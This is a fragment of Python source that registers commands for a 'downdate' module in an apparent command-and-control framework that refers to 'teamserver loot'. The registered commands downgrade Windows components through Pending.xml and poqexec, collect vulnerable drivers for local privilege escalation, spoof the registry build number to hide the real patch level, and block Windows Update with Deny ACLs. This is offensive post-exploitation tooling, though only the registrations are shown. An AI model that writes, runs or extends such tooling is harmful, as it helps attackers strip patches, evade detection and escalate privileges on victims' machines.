                "downdate stage --preset afd --dry-run")
RegisterCommand(dd_rollback, "downdate", "rollback",
                "Restore backed-up files via poqexec and TrustedInstaller start type (--confirm)",
                0, "[--backup-dir DIR] [--reboot] [--reboot-timeout SEC] --confirm", "downdate rollback --confirm")
RegisterCommand(dd_collect, "downdate", "collect",
                "Collect vulnerable drivers/DLLs from target and pull them into teamserver loot",
                0, "[--preset P | --file SPEC... | --find PATTERN] [--all] [--outdir DIR] [--no-download]",
                "downdate collect --preset lpe-drivers")
RegisterCommand(dd_spoof, "downdate", "spoof",
                "Set or restore registry CurrentBuild/CurrentBuildNumber/UBR (cosmetic for winver/registry readers)",
                0, "(--build NUM --ubr NUM | --restore) [--dry-run] --confirm", "downdate spoof --build 22621 --ubr 3155 --dry-run")
RegisterCommand(dd_presets, "downdate", "presets", "List built-in stage and collect presets", 0, "", "")
RegisterCommand(dd_help, "downdate", "help", "Show downdate help", 0, "", "")
RegisterCommand(dd_lockdown, "downdate", "lockdown",
                "Strongly block Windows Update (Start=4 + ACL Deny on service keys + policies + stop)",
                0, "[--soft] [--dry-run] --confirm", "downdate lockdown --confirm")
RegisterCommand(dd_unlock, "downdate", "unlock",
                "Strongly restore Windows Update (strip any Deny ACLs, fix Start/policies/DLLs/tasks, no backup needed)",
                0, "[--light] [--clear-pending] [--dry-run] --confirm", "downdate unlock --confirm")

try:
    from maelstrom import RegisterModule
    RegisterModule("downdate", "Windows component downgrade via Pending.xml/poqexec + spoof + loot collector", "API Only",
                   "downdate [info|stage|rollback|collect|spoof|presets|help]", "downdate info", "")
except ImportError:
    pass
